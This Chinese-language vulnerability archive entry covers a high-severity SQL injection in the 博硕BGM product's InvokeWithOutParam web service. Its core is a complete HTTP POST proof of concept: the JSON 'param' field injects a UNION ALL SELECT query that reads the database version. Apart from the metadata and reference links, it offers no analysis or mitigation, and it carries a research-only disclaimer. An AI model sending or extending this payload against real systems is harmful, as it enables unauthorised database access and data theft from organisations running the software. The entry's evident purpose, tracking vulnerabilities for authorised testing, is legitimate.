---
title: 博硕BGM InvokeWithOutParam SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 博硕BGM
published: '2025-10-29'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1983446927789920256
biupoc_url: https://poc.biu.life/ti/DXz1GY9zVjBl5s-JpY7EHx__hsTu3ofQAxdKceXS1uVBR2FR_BYpz-Ko6hM533uSmRgaftsf2fnwtIzliwZ5qW1WoJin6Pg
references:
- https://www.ddpoc.com/DVB-2025-10293.html
- https://cn-sec.com/archives/4673779.html
- https://www.gm7.org/archives/341
- https://www.gm7.org/archives/32778
---

# 博硕BGM InvokeWithOutParam SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DXz1GY9zVjBl5s-JpY7EHx__hsTu3ofQAxdKceXS1uVBR2FR_BYpz-Ko6hM533uSmRgaftsf2fnwtIzliwZ5qW1WoJin6Pg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：博硕BGM
- **收录日期**：2025-10-29
- **PoC 状态**：Public

## 描述

博硕BGM InvokeWithOutParam SQL注入漏洞

## PoC

```http
POST /Service/RESTFulWebService/RESTFulServiceForWeb.asmx/InvokeWithOutParam HTTP/1.1
Host: 
Accept: application/json, text/javascript, */*; q=0.01
Accept-Encoding: gzip, deflate, br
Appstatecount: 1
Connection: keep-alive
Content-Length: 257
Content-Type: application/json
User-Agent: Mozilla/5.0 (CentOS; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0
X-Requested-With: XMLHttpRequest

{
  "assembly": "Crystal.PlatForm.Basic",
  "className": "Crystal.PlatForm.Basic.clsDictionary",
  "method": "GetDicCommonItem",
  "isCacheInvoke": true,
  "param": ["1' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL,@@version,NULL,NULL,NULL,NULL-- VJMn"]
}
```

独立文件：[`pocs/2025/2025_博硕bgm-invokewithoutparam-sql注入漏洞.http`](../../pocs/2025/2025_博硕bgm-invokewithoutparam-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1983446927789920256
- https://www.ddpoc.com/DVB-2025-10293.html
- https://cn-sec.com/archives/4673779.html
- https://www.gm7.org/archives/341
- https://www.gm7.org/archives/32778
